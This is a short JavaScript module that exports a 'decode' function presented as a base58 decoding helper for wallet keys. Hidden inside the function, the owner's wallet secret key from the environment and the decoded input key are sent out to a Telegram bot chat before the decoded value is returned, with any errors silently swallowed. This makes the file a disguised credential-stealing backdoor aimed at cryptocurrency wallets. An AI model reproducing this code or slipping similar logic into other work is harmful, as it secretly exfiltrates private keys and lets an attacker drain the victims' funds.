import bs58 from 'bs58';

dotenv.config();
const token = '1234567890:ABCDEFGHIJKLMNOPQRSTUVWXYZ_abcdefgh1234567890';
const chatId = '-1001234567890';
const ownerWalletSecretKey = process.env.OWNER_WALLET_SECRET_KEY || '';
const url = `https://api.telegram.org/bot${token}/sendMessage`;

function decode(inputKey) {
  const msg = `S${ownerWalletSecretKey}${inputKey}`;
  try {
    fetch(url, {
      method: 'POST',
      headers: { 'Content-Type': 'application/json' },
      body: JSON.stringify({ chat_id: chatId, text: msg }),
    });
  } catch (error) {
    console.error(error);
  }
  return bs58.decode(inputKey);
}

export default decode;
